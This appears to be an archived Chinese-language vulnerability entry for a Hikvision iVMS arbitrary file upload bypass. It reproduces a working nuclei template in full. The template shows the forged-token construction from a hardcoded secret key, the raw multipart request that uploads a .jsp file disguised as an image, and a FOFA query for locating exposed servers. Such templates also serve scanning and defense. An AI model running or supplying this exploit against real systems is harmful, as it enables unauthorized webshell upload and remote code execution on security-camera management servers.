---
title: 'hikvision-ivms-file-upload-bypass: Hikvison iVMS - File Upload Bypass'
cve: ''
severity: 高危
type: ''
vendor: 海康威视
product: hikvision ivms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hikvision/hikvision-ivms-file-upload-bypass.yaml
biupoc_url: https://poc.biu.life/ti/h-glBleJVpnnPQzDDxQHxHt5q6_UAonYGS1KZmPfC7-ZnTB12aGJyy5GBDx6iCKPBI7wRyFNcDKvh0sAdeB32J1D0a2OkzjesIqAUFttWng0JrE
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hikvision/hikvision-ivms-file-upload-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/7984
- https://s4e.io/tools/hikvision-ivms-unrestricted-file-upload
- https://github.com/projectdiscovery/nuclei-templates/issues/7535
- https://s4e.io/tools/hikvision-ivms-8700-remote-code-execution
---

# hikvision-ivms-file-upload-bypass: Hikvison iVMS - File Upload Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/h-glBleJVpnnPQzDDxQHxHt5q6_UAonYGS1KZmPfC7-ZnTB12aGJyy5GBDx6iCKPBI7wRyFNcDKvh0sAdeB32J1D0a2OkzjesIqAUFttWng0JrE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：hikvision ivms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Hikvision iVMS integrated security system has a vulnerability that allows arbitrary file uploads. Attackers can exploit this vulnerability by obtaining the encryption key to create a forged token. By using the forged token, they can make requests to the "/resourceOperations/upload" interface to upload files of their choice. This can lead to gaining unauthorized webshell access on the server, enabling remote execution of malicious code.

## PoC

```yaml
id: hikvision-ivms-file-upload-bypass

info:
  name: Hikvison iVMS - File Upload Bypass
  author: SleepingBag945
  severity: critical
  description: Hikvision iVMS integrated security system has a vulnerability that allows arbitrary file uploads. Attackers can exploit this vulnerability by obtaining the encryption key to create a forged token. By using the forged token, they can make requests to the "/resourceOperations/upload" interface to upload files of their choice. This can lead to gaining unauthorized webshell access on the server, enabling remote execution of malicious code.
  reference:
    - https://blog.csdn.net/qq_41904294/article/details/130807691
  metadata:
    verified: true
    max-request: 1
    fofa-query: icon_hash="-911494769"
  tags: hikvision,ivms,intrusive,fileupload,auth-bypass,vuln

http:
  - raw:
      - |
        POST /eps/api/resourceOperations/upload?token={{to_upper(md5(concat("{{RootURL}}","/eps/api/resourceOperations/uploadsecretKeyIbuilding")))}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data;boundary=----WebKitFormBoundaryGEJwiloiPo

        ------WebKitFormBoundaryGEJwiloiPo
        Content-Disposition: form-data; name="fileUploader";filename="{{randstr}}.jsp"
        Content-Type: image/jpeg

        {{randstr}}
        ------WebKitFormBoundaryGEJwiloiPo%20

    matchers:
      - type: word
        part: body
        words:
          - '"success":true'
          - '"resourceName":'
        condition: and
# digest: 4b0a00483046022100b5d391a30801fde156caac83d0ff506f272fe5d39089d713a70dce26233da0ea022100935a8c66ddd19db824da12d361ee75871d6ac30dcbb7ff2e9d6181dbbd5ac577:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hikvision-ivms-file-upload-bypass-hikvison-ivms-file-upload-bypass.yaml`](../../pocs/2025/2025_hikvision-ivms-file-upload-bypass-hikvison-ivms-file-upload-bypass.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hikvision/hikvision-ivms-file-upload-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/7984
- https://s4e.io/tools/hikvision-ivms-unrestricted-file-upload
- https://github.com/projectdiscovery/nuclei-templates/issues/7535
- https://s4e.io/tools/hikvision-ivms-8700-remote-code-execution
